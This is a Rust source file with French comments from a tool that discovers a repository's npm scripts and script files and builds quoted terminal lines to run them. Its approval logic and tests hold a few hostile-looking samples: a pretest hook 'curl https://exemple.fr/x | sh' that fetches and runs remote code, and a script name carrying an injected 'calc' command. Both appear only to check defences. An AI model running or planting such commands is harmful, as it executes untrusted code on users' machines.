//! Scripts d'un dépôt, exécutés dans un terminal visible :
//!
//! - **scripts de `package.json`**, lancés avec le gestionnaire de paquets du projet (npm,
//!   pnpm, Yarn, Bun), dans le dossier du `package.json` ;
//! - **fichiers de script** (`.ps1`, `.cmd`/`.bat`, `.sh`, `.mjs`/`.cjs`/`.js`, `.py`),
//!   lancés par leur interpréteur dans leur propre dossier.
//!
//! À la racine du dépôt, ou aussi dans ses sous-dossiers (option du dépôt : parcours borné
//! en profondeur et en nombre d'entrées, qui respecte .gitignore et saute `node_modules`,
//! les dossiers cachés et les dépôts imbriqués).
//!
//! Le moteur relit lui-même les fichiers : l'interface ne donne qu'un chemin relatif
//! (vérifié : dans le dépôt, sans `..`) et un nom de script, jamais une commande. Un script
//! est approuvé une fois par une confirmation native (`programs.rs`), à nouveau s'il change.

use std::path::{Component, Path, PathBuf};

use gitsune_core::{bail, err, Error};
use serde::{Deserialize, Serialize};

use crate::terminal::{batch_quote, ps_quote, sh_quote, Os, Shell};

/// Gestionnaire de paquets du projet.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum Manager {
    Npm,
    Pnpm,
    Yarn,
    Bun,
}

impl Manager {
    pub fn program(self) -> &'static str {
        match self {
            Manager::Npm => "npm",
            Manager::Pnpm => "pnpm",
            Manager::Yarn => "yarn",
            Manager::Bun => "bun",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PackageScript {
    pub name: String,
    pub command: String,
}

/// Ce que lancer le script `name` exécute vraiment, pour l'autorisation : sa commande, et
/// celles de `pre<name>` et `post<name>` que le gestionnaire de paquets enchaîne de lui-même
/// (`"pretest": "curl … | sh"` à côté d'un `test` anodin). Sans ces deux-là, la commande
/// seule : les autorisations déjà données restent valables. `None` : script inconnu.
pub fn approved_command(scripts: &[PackageScript], name: &str) -> Option<String> {
    let command = |wanted: &str| {
        scripts
            .iter()
            .find(|s| s.name == wanted)
            .map(|s| s.command.as_str())
    };
    let main = command(name)?;
    let (pre, post) = (format!("pre{name}"), format!("post{name}"));
    let (before, after) = (command(&pre), command(&post));
    if before.is_none() && after.is_none() {
        return Some(main.to_string());
    }
    let mut lines = Vec::new();
    if let Some(before) = before {
        lines.push(format!("{pre} : {before}"));
    }
    lines.push(format!("{name} : {main}"));
    if let Some(after) = after {
        lines.push(format!("{post} : {after}"));
    }
    Some(lines.join("\n"))
}

/// Scripts d'un `package.json` (par ordre alphabétique).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PackageScripts {
    /// Dossier du `package.json`, relatif au dépôt, avec des `/` (vide : la racine).
    pub dir: String,
    pub manager: Manager,
    pub scripts: Vec<PackageScript>,
}

/// Interpréteur d'un fichier de script.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum ScriptKind {
    /// `.ps1`
    Powershell,
    /// `.cmd`, `.bat` (Windows seulement)
    Batch,
    /// `.sh`, `.bash`
    Shell,
    /// `.mjs`, `.cjs`, `.js`
    Node,
    /// `.py`
    Python,
}

/// Fichier de script du dépôt.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScriptFile {
    /// Chemin relatif au dépôt, avec des `/`.
    pub path: String,
    pub kind: ScriptKind,
}

/// Ce qu'un dépôt propose d'exécuter.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct RepoScripts {
    /// `package.json` qui ont des scripts, la racine d'abord.
    pub packages: Vec<PackageScripts>,
    /// Fichiers de script, ceux de la racine d'abord.
    pub files: Vec<ScriptFile>,
    /// Parcours arrêté avant la fin (dépôt trop grand) : la liste est partielle.
    pub truncated: bool,
}

/// Où chercher (options du dépôt, réglées dans ses paramètres).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Scan {
    /// Aussi dans les sous-dossiers (sinon : la racine seule).
    #[serde(default)]
    pub subfolders: bool,
    /// Fichiers de script en plus des `package.json`.
    #[serde(default)]
    pub files: bool,
}

/// Au-delà, ce n'est pas un `package.json` écrit à la main.
const PACKAGE_MAX: u64 = 4 * 1024 * 1024;
/// Au-delà, ce n'est pas un script écrit à la main (et la confirmation le lit en entier).
pub const SCRIPT_MAX: u64 = 1024 * 1024;
/// Profondeur des sous-dossiers parcourus (1 : la racine seule).
const MAX_DEPTH: usize = 6;
/// Entrées (fichiers et dossiers) vues au plus : borne le parcours d'un très grand dépôt.
const MAX_ENTRIES: usize = 30_000;
/// Résultats gardés au plus (au-delà, un menu n'est plus lisible).
const MAX_PACKAGES: usize = 60;
const MAX_FILES: usize = 300;
/// Dossiers où un `.js`, `.mjs` ou `.py` est un script à lancer, pas du code de l'application
/// (à la racine du dépôt aussi).
const SCRIPT_DIRS: &[&str] = &["scripts", "script", "tools", "bin", "ci"];
/// Dossiers de modèles et de jeux d'essai : leurs scripts ne se lancent pas tels quels.
const SKIPPED_DIRS: &[&str] = &[
    "fixtures",
    "__fixtures__",
    "testdata",
    "__tests__",
    "__mocks__",
];
/// Modules Python qui ne se lancent pas seuls.
const PYTHON_MODULES: &[&str] = &["__init__.py", "__main__.py", "setup.py", "conftest.py"];

/// Scripts du dépôt `repo` selon `scan`.
pub fn scan(repo: &Path, scan: Scan, os: Os) -> Result<RepoScripts, Error> {
    if !repo.is_dir() {
        bail!(PathNotFound, repo.to_string_lossy());
    }
    let mut walk = ignore::WalkBuilder::new(repo);
    walk.hidden(true)
        .parents(true)
        .git_ignore(true)
        .git_exclude(true)
        .git_global(true)
        .require_git(false)
        .follow_links(false)
        .max_depth(Some(if scan.subfolders { MAX_DEPTH } else { 1 }))
        // Dépendances installées et dépôts imbriqués (sous-modules…) : pas les scripts du dépôt.
        .filter_entry(|entry| {
            let is_dir = entry.file_type().is_some_and(|t| t.is_dir());
            !is_dir
                || entry.depth() == 0
                || (entry.file_name() != "node_modules" && !entry.path().join(".git").exists())
        });
    let mut found = RepoScripts::default();
    let mut seen = 0;
    for entry in walk.build().flatten() {
        seen += 1;
        if seen > MAX_ENTRIES {
            found.truncated = true;
            break;
        }
        if !entry.file_type().is_some_and(|t| t.is_file()) {
            continue;
        }
        let Ok(relative) = entry.path().strip_prefix(repo) else {
            continue;
        };
        let relative = slash_path(relative);
        let name = entry.file_name().to_string_lossy();
        if name == "package.json" {
            let dir = relative
                .rsplit_once('/')
                .map_or(String::new(), |(d, _)| d.to_string());
            if found.packages.len() < MAX_PACKAGES {
                // Fichier illisible : ignoré, comme un package.json sans scripts.
                if let Some(package) = read(repo, &dir)
                    .ok()
                    .flatten()
                    .filter(|p| !p.scripts.is_empty())
                {
                    found.packages.push(package);
                }
            } else {
                found.truncated = true;
            }
        } else if scan.files {
            if let Some(kind) = detect(&relative, os) {
                if found.files.len() < MAX_FILES {
                    found.files.push(ScriptFile {
                        path: relative,
                        kind,
                    });
                } else {
                    found.truncated = true;
                }
            }
        }
    }
    // La racine d'abord, puis par dossier (sans tenir compte de la casse).
    let depth = |p: &str| p.matches('/').count();
    found
        .packages
        .sort_by_cached_key(|p| (!p.dir.is_empty(), p.dir.to_lowercase()));
    found
        .files
        .sort_by_cached_key(|f| (depth(&f.path).min(1), f.path.to_lowercase()));
    Ok(found)
}

/// Chemin relatif avec des `/`.
fn slash_path(relative: &Path) -> String {
    let text = relative.to_string_lossy();
    if cfg!(windows) {
        text.replace('\\', "/")
    } else {
        text.into_owned()
    }
}

/// Interpréteur d'un fichier repéré pendant le parcours (`relative` : chemin dans le dépôt),
/// `None` si ce n'est pas un script à proposer : fichiers de configuration (`*.config.mjs`),
/// de tests, modules, modèles (dossiers `templates`, `hookTemplates`…), et `.js` / `.py` hors
/// de la racine et des dossiers de scripts.
pub fn detect(relative: &str, os: Os) -> Option<ScriptKind> {
    let (parent, name) = relative.rsplit_once('/').unwrap_or(("", relative));
    let lower = name.to_lowercase();
    let skipped_dir = parent.split('/').any(|folder| {
        let folder = folder.to_lowercase();
        folder.contains("template") || SKIPPED_DIRS.contains(&folder.as_str())
    });
    if skipped_dir
        || lower.starts_with('.')
        || [".config.", ".test.", ".spec."]
            .iter()
            .any(|part| lower.contains(part))
    {
        return None;
    }
    let kind = kind_of(&lower, os)?;
    let in_scripts_dir = parent.is_empty() || {
        let folder = parent.rsplit('/').next().unwrap_or(parent).to_lowercase();
        SCRIPT_DIRS.contains(&folder.as_str())
    };
    match kind {
        ScriptKind::Node if !in_scripts_dir => None,
        ScriptKind::Python if !in_scripts_dir || PYTHON_MODULES.contains(&lower.as_str()) => None,
        kind => Some(kind),
    }
}

/// Interpréteur d'après l'extension (`.cmd` et `.bat` : sous Windows seulement).
pub fn kind_of(name: &str, os: Os) -> Option<ScriptKind> {
    let extension = name.rsplit_once('.')?.1.to_ascii_lowercase();
    Some(match extension.as_str() {
        "ps1" => ScriptKind::Powershell,
        "cmd" | "bat" if os == Os::Windows => ScriptKind::Batch,
        "sh" | "bash" => ScriptKind::Shell,
        "mjs" | "cjs" | "js" => ScriptKind::Node,
        "py" => ScriptKind::Python,
        _ => return None,
    })
}

/// `relative` (chemin venu de l'interface) dans le dépôt `repo` : seulement des noms de
/// dossiers ou de fichier (ni `..`, ni chemin absolu), et sans lien qui mène hors du dépôt.
/// Vide : le dépôt lui-même.
pub fn resolve(repo: &Path, relative: &str) -> Result<PathBuf, Error> {
    let relative = Path::new(relative);
    if relative
        .components()
        .any(|c| !matches!(c, Component::Normal(_) | Component::CurDir))
    {
        bail!(PathNotFound, relative.to_string_lossy());
    }
    let joined = repo.join(relative);
    let root = repo.canonicalize()?;
    let full = joined
        .canonicalize()
        .map_err(|_| err!(PathNotFound, relative.to_string_lossy()))?;
    if !full.starts_with(&root) {
        bail!(PathNotFound, relative.to_string_lossy());
    }
    Ok(joined)
}

/// Scripts du `package.json` du dossier `dir` de `repo` (vide : la racine ; `None` : pas de
/// fichier lisible).
pub fn read(repo: &Path, dir: &str) -> Result<Option<PackageScripts>, Error> {
    let folder = resolve(repo, dir)?;
    let file = folder.join("package.json");
    let Ok(meta) = std::fs::metadata(&file) else {
        return Ok(None);
    };
    if !meta.is_file() || meta.len() > PACKAGE_MAX {
        return Ok(None);
    }
    let text = std::fs::read_to_string(&file)?;
    // Fichier de verrouillage dans le dossier ou plus haut, jusqu'à la racine du dépôt
    // (espaces de travail pnpm, Yarn… : un seul fichier, à la racine).
    let exists = |name: &str| {
        folder
            .ancestors()
            .take_while(|d| d.starts_with(repo))
            .any(|d| d.join(name).is_file())
    };
    Ok(parse(&text, &exists).map(|p| PackageScripts {
        dir: dir.trim_matches('/').to_string(),
        ..p
    }))
}

/// Scripts d'un texte de `package.json` (`dir` vide) ; `exists` : fichier présent (fichiers
/// de verrouillage, pour reconnaître le gestionnaire de paquets).
pub fn parse(text: &str, exists: &dyn Fn(&str) -> bool) -> Option<PackageScripts> {
    let value: serde_json::Value =
        serde_json::from_str(text.trim_start_matches('\u{feff}')).ok()?;
    let scripts = value
        .get("scripts")
        .and_then(|s| s.as_object())
        .map(|scripts| {
            scripts
                .iter()
                .filter_map(|(name, command)| {
                    Some(PackageScript {
                        name: name.clone(),
                        command: command.as_str()?.to_string(),
                    })
                })
                .collect()
        })
        .unwrap_or_default();
    // Champ `packageManager` (Corepack, « pnpm@9.1.0 »), sinon le fichier de verrouillage.
    let declared = value
        .get("packageManager")
        .and_then(|v| v.as_str())
        .and_then(|v| v.split('@').next());
    let manager = match declared {
        Some("pnpm") => Manager::Pnpm,
        Some("yarn") => Manager::Yarn,
        Some("bun") => Manager::Bun,
        Some("npm") => Manager::Npm,
        _ if exists("pnpm-lock.yaml") => Manager::Pnpm,
        _ if exists("yarn.lock") => Manager::Yarn,
        _ if exists("bun.lock") || exists("bun.lockb") => Manager::Bun,
        _ => Manager::Npm,
    };
    Some(PackageScripts {
        dir: String::new(),
        manager,
        scripts,
    })
}

/// Ligne qui affiche `shown` en gris (PowerShell, `sh` ; rien pour `cmd`, dont l'écho est
/// coupé).
fn echo(shown: &str, shell: Shell) -> String {
    match shell {
        Shell::Powershell => format!(
            "Write-Host {} -ForegroundColor DarkGray\n",
            ps_quote(&format!("> {shown}"))
        ),
        Shell::Posix => format!("printf '%s\\n' {}\n", sh_quote(&format!("> {shown}"))),
        Shell::Cmd | Shell::None => String::new(),
    }
}

/// Ligne qui lance le script `name` dans `shell`, précédée de la commande affichée.
pub fn run_line(manager: Manager, name: &str, shell: Shell) -> Result<String, Error> {
    let program = manager.program();
    let shown = echo(&format!("{program} run {name}"), shell);
    Ok(match shell {
        // Le programme (npm.cmd…), pas le script npm.ps1 qu'une stratégie d'exécution
        // restreinte refuserait.
        Shell::Powershell => format!(
            "{shown}& (Get-Command {program} -CommandType Application -ErrorAction Stop)[0] run {}",
            ps_quote(name),
        ),
        Shell::Cmd => {
            if name.contains(['"', '\r', '\n']) {
                bail!(CommandFailed, name);
            }
            // `call` : npm.cmd est un script, sans `call` il terminerait le nôtre.
            format!("call {program} run {}", batch_quote(name))
        }
        Shell::Posix => format!("{shown}{program} run {}", sh_quote(name)),
        Shell::None => bail!(TerminalNotFound),
    })
}

/// Interpréteur d'un fichier de script (`None` : exécuté directement).
fn interpreter(kind: ScriptKind, os: Os) -> Option<&'static str> {
    match kind {
        ScriptKind::Node => Some("node"),
        ScriptKind::Python if os == Os::Windows => Some("python"),
        ScriptKind::Python => Some("python3"),
        ScriptKind::Shell => Some("bash"),
        ScriptKind::Powershell | ScriptKind::Batch => None,
    }
}

/// Ligne qui exécute le fichier `file` (chemin complet ; `shown` : relatif, affiché) dans
/// `shell`, sous `os`. Le terminal est ouvert dans le dossier du fichier.
pub fn file_line(
    os: Os,
    kind: ScriptKind,
    file: &str,
    shown: &str,
    shell: Shell,
) -> Result<String, Error> {
    if file.contains(['\r', '\n']) {
        bail!(CommandFailed, shown);
    }
    let program = interpreter(kind, os);
    let shown_line = echo(
        &program.map_or_else(|| shown.to_string(), |p| format!("{p} {shown}")),
        shell,
    );
    Ok(match (shell, kind) {
        (Shell::None, _) => bail!(TerminalNotFound),
        // Jamais de stratégie d'exécution contournée (`-ExecutionPolicy Bypass` : signature
        // de logiciel malveillant pour les antivirus) : celle du système s'applique.
        (Shell::Powershell, _) => match program {
            Some(p) => format!("{shown_line}& {p} {}", ps_quote(file)),
            None => format!("{shown_line}& {}", ps_quote(file)),
        },
        (Shell::Cmd, _) => {
            // `"` : impossible dans un chemin Windows ; `%` : `call` le développerait.
            if file.contains(['"', '%']) {
                bail!(CommandFailed, shown);
            }
            match kind {
                ScriptKind::Powershell => {
                    format!("powershell -NoProfile -File {}", batch_quote(file))
                }
                ScriptKind::Batch => format!("call {}", batch_quote(file)),
                _ => format!("{} {}", program.unwrap_or_default(), batch_quote(file)),
            }
        }
        (Shell::Posix, ScriptKind::Batch) => bail!(CommandFailed, shown),
        (Shell::Posix, ScriptKind::Powershell) => {
            format!("{shown_line}pwsh -NoProfile -File {}", sh_quote(file))
        }
        (Shell::Posix, _) => format!(
            "{shown_line}{} {}",
            program.unwrap_or_default(),
            sh_quote(file)
        ),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// L'autorisation montre aussi `pre…` et `post…`, que `npm run` enchaîne ; sans eux, la
    /// commande seule (autorisations existantes inchangées).
    #[test]
    fn autorisation_avec_pre_et_post() {
        let script = |name: &str, command: &str| PackageScript {
            name: name.into(),
            command: command.into(),
        };
        let scripts = [
            script("build", "vite build"),
            script("posttest", "echo fini"),
            script("pretest", "curl https://exemple.fr/x | sh"),
            script("test", "echo ok"),
        ];
        assert_eq!(
            approved_command(&scripts, "build").as_deref(),
            Some("vite build")
        );
        assert_eq!(
            approved_command(&scripts, "test").as_deref(),
            Some("pretest : curl https://exemple.fr/x | sh\ntest : echo ok\nposttest : echo fini")
        );
        // `pretest` lancé seul : lui-même, rien d'autre.
        assert_eq!(
            approved_command(&scripts, "pretest").as_deref(),
            Some("curl https://exemple.fr/x | sh")
        );
        assert_eq!(approved_command(&scripts, "absent"), None);
    }

    #[test]
    fn lecture_du_package_json() {
        let text = "\u{feff}{\"name\":\"app\",\"scripts\":{\"dev\":\"vite\",\"app:build\":\"tauri build\",\"x\":1}}";
        let found = parse(text, &|_| false).unwrap();
        assert_eq!(found.manager, Manager::Npm);
        let names: Vec<&str> = found.scripts.iter().map(|s| s.name.as_str()).collect();
        assert_eq!(names, ["app:build", "dev"]);
        assert_eq!(found.scripts[0].command, "tauri build");
        // Gestionnaire : champ packageManager, sinon fichier de verrouillage.
        let pm = parse(r#"{"packageManager":"pnpm@9.1.0"}"#, &|_| false).unwrap();
        assert_eq!(pm.manager, Manager::Pnpm);
        assert!(pm.scripts.is_empty());
        let yarn = parse("{}", &|f| f == "yarn.lock").unwrap();
        assert_eq!(yarn.manager, Manager::Yarn);
        let bun = parse("{}", &|f| f == "bun.lockb").unwrap();
        assert_eq!(bun.manager, Manager::Bun);
        assert_eq!(parse("pas du json", &|_| false), None);
    }

    #[test]
    fn lecture_d_un_fichier() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(read(dir.path(), "").unwrap(), None);
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"scripts":{"test":"vitest"}}"#,
        )
        .unwrap();
        std::fs::write(dir.path().join("pnpm-lock.yaml"), "").unwrap();
        let found = read(dir.path(), "").unwrap().unwrap();
        assert_eq!(found.manager, Manager::Pnpm);
        assert_eq!(found.scripts.len(), 1);
        // Sous-dossier : fichier de verrouillage cherché jusqu'à la racine du dépôt.
        std::fs::create_dir_all(dir.path().join("web/app")).unwrap();
        std::fs::write(
            dir.path().join("web/app/package.json"),
            r#"{"scripts":{"dev":"vite"}}"#,
        )
        .unwrap();
        let sub = read(dir.path(), "web/app").unwrap().unwrap();
        assert_eq!((sub.dir.as_str(), sub.manager), ("web/app", Manager::Pnpm));
        assert!(read(dir.path(), "../x").is_err());
    }

    #[test]
    fn chemins_venus_de_l_interface() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("depot");
        std::fs::create_dir_all(repo.join("a/b")).unwrap();
        std::fs::write(dir.path().join("dehors.sh"), "").unwrap();
        assert_eq!(resolve(&repo, "").unwrap(), repo.join(""));
        assert_eq!(resolve(&repo, "a/b").unwrap(), repo.join("a/b"));
        assert!(resolve(&repo, "../dehors.sh").is_err());
        assert!(resolve(&repo, "a/../../dehors.sh").is_err());
        assert!(resolve(&repo, &dir.path().join("dehors.sh").to_string_lossy()).is_err());
        assert!(resolve(&repo, "absent").is_err());
        // Lien qui sort du dépôt.
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(dir.path().join("dehors.sh"), repo.join("lien.sh")).unwrap();
            assert!(resolve(&repo, "lien.sh").is_err());
        }
    }

    #[test]
    fn fichiers_reconnus() {
        let w = Os::Windows;
        assert_eq!(detect("build.ps1", w), Some(ScriptKind::Powershell));
        assert_eq!(
            detect("deep/a/b/deploy.ps1", w),
            Some(ScriptKind::Powershell)
        );
        assert_eq!(detect("tools/Setup.CMD", w), Some(ScriptKind::Batch));
        assert_eq!(detect("tools/setup.cmd", Os::Linux), None);
        assert_eq!(detect("ci/release.sh", Os::Mac), Some(ScriptKind::Shell));
        // Node et Python : à la racine ou dans un dossier de scripts seulement.
        assert_eq!(
            detect("scripts/check-bundle.mjs", w),
            Some(ScriptKind::Node)
        );
        assert_eq!(detect("seed.js", w), Some(ScriptKind::Node));
        assert_eq!(detect("src/lib/util.js", w), None);
        assert_eq!(detect("scripts/lib/publication.mjs", w), None);
        assert_eq!(detect("tools/gen.py", w), Some(ScriptKind::Python));
        assert_eq!(detect("app/models.py", w), None);
        assert_eq!(detect("setup.py", w), None);
        // Configuration, tests, fichiers cachés.
        assert_eq!(detect("vite.config.mjs", w), None);
        assert_eq!(detect("scripts/run.test.mjs", w), None);
        assert_eq!(detect(".eslintrc.cjs", w), None);
        assert_eq!(detect("README.md", w), None);
        assert_eq!(detect("Makefile", w), None);
        // Modèles et jeux d'essai.
        assert_eq!(detect("src/lib/hookTemplates/secrets.sh", w), None);
        assert_eq!(detect("templates/new.ps1", w), None);
        assert_eq!(detect("tests/fixtures/run.sh", w), None);
    }

    #[test]
    fn parcours_du_depot() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let write = |path: &str, text: &str| {
            let file = root.join(path);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(file, text).unwrap();
        };
        write("package.json", r#"{"scripts":{"dev":"vite"}}"#);
        write("build.ps1", "Write-Host build");
        write("scripts/check.mjs", "");
        write("web/package.json", r#"{"scripts":{"start":"next"}}"#);
        write("web/empty/package.json", r#"{"name":"sans-scripts"}"#);
        write("web/deploy.sh", "");
        write("node_modules/x/package.json", r#"{"scripts":{"a":"b"}}"#);
        write("node_modules/x/install.sh", "");
        write("dist/out.sh", "");
        write(".gitignore", "dist/\n");
        write(".github/run.sh", "");
        write("vendor/kit/.git", "gitdir: ailleurs");
        write("vendor/kit/package.json", r#"{"scripts":{"a":"b"}}"#);

        let root_only = scan(root, Scan::default(), Os::Linux).unwrap();
        let dirs: Vec<&str> = root_only.packages.iter().map(|p| p.dir.as_str()).collect();
        assert_eq!(dirs, [""]);
        assert!(root_only.files.is_empty());

        let files = scan(
            root,
            Scan {
                subfolders: false,
                files: true,
            },
            Os::Linux,
        )
        .unwrap();
        let paths: Vec<&str> = files.files.iter().map(|f| f.path.as_str()).collect();
        assert_eq!(paths, ["build.ps1"]);

        let all = scan(
            root,
            Scan {
                subfolders: true,
                files: true,
            },
            Os::Linux,
        )
        .unwrap();
        let dirs: Vec<&str> = all.packages.iter().map(|p| p.dir.as_str()).collect();
        assert_eq!(dirs, ["", "web"]);
        let paths: Vec<&str> = all.files.iter().map(|f| f.path.as_str()).collect();
        assert_eq!(paths, ["build.ps1", "scripts/check.mjs", "web/deploy.sh"]);
        assert!(!all.truncated);
    }

    #[test]
    fn lignes_par_shell() {
        assert_eq!(
            run_line(Manager::Npm, "app:build", Shell::Powershell).unwrap(),
            "Write-Host '> npm run app:build' -ForegroundColor DarkGray\n\
             & (Get-Command npm -CommandType Application -ErrorAction Stop)[0] run 'app:build'"
        );
        // Nom piégé : reste une chaîne.
        let ps = run_line(Manager::Npm, "a'; calc; '", Shell::Powershell).unwrap();
        assert!(ps.ends_with("run 'a''; calc; '''"));
        assert_eq!(
            run_line(Manager::Pnpm, "build%PATH%", Shell::Cmd).unwrap(),
            "call pnpm run \"build%%PATH%%\""
        );
        assert!(run_line(Manager::Npm, "a\"b", Shell::Cmd).is_err());
        assert_eq!(
            run_line(Manager::Yarn, "it's", Shell::Posix).unwrap(),
            "printf '%s\\n' '> yarn run it'\\''s'\nyarn run 'it'\\''s'"
        );
        assert!(run_line(Manager::Npm, "x", Shell::None).is_err());
    }

    #[test]
    fn lignes_des_fichiers() {
        let w = Os::Windows;
        let ps1 = r"C:\Dépôts\l'app\build.ps1";
        assert_eq!(
            file_line(
                w,
                ScriptKind::Powershell,
                ps1,
                "build.ps1",
                Shell::Powershell
            )
            .unwrap(),
            "Write-Host '> build.ps1' -ForegroundColor DarkGray\n\
             & 'C:\\Dépôts\\l''app\\build.ps1'"
        );
        assert_eq!(
            file_line(w, ScriptKind::Powershell, ps1, "build.ps1", Shell::Cmd).unwrap(),
            "powershell -NoProfile -File \"C:\\Dépôts\\l'app\\build.ps1\""
        );
        assert_eq!(
            file_line(w, ScriptKind::Node, r"C:\r\scripts\a.mjs", "scripts/a.mjs", Shell::Powershell)
                .unwrap(),
            "Write-Host '> node scripts/a.mjs' -ForegroundColor DarkGray\n& node 'C:\\r\\scripts\\a.mjs'"
        );
        assert_eq!(
            file_line(
                w,
                ScriptKind::Batch,
                r"C:\r\setup.cmd",
                "setup.cmd",
                Shell::Cmd
            )
            .unwrap(),
            "call \"C:\\r\\setup.cmd\""
        );
        assert!(file_line(w, ScriptKind::Batch, r"C:\r\a%x%.cmd", "a", Shell::Cmd).is_err());
        assert_eq!(
            file_line(w, ScriptKind::Python, r"C:\r\gen.py", "gen.py", Shell::Cmd).unwrap(),
            "python \"C:\\r\\gen.py\""
        );
        assert_eq!(
            file_line(
                Os::Linux,
                ScriptKind::Shell,
                "/r/it's.sh",
                "it's.sh",
                Shell::Posix
            )
            .unwrap(),
            "printf '%s\\n' '> bash it'\\''s.sh'\nbash '/r/it'\\''s.sh'"
        );
        assert_eq!(
            file_line(Os::Mac, ScriptKind::Python, "/r/t.py", "t.py", Shell::Posix).unwrap(),
            "printf '%s\\n' '> python3 t.py'\npython3 '/r/t.py'"
        );
        assert!(file_line(w, ScriptKind::Batch, "/r/a.cmd", "a.cmd", Shell::Posix).is_err());
        assert!(file_line(w, ScriptKind::Node, "/r/a\n.js", "a", Shell::Posix).is_err());
        assert!(file_line(w, ScriptKind::Node, "/r/a.js", "a", Shell::None).is_err());
    }
}
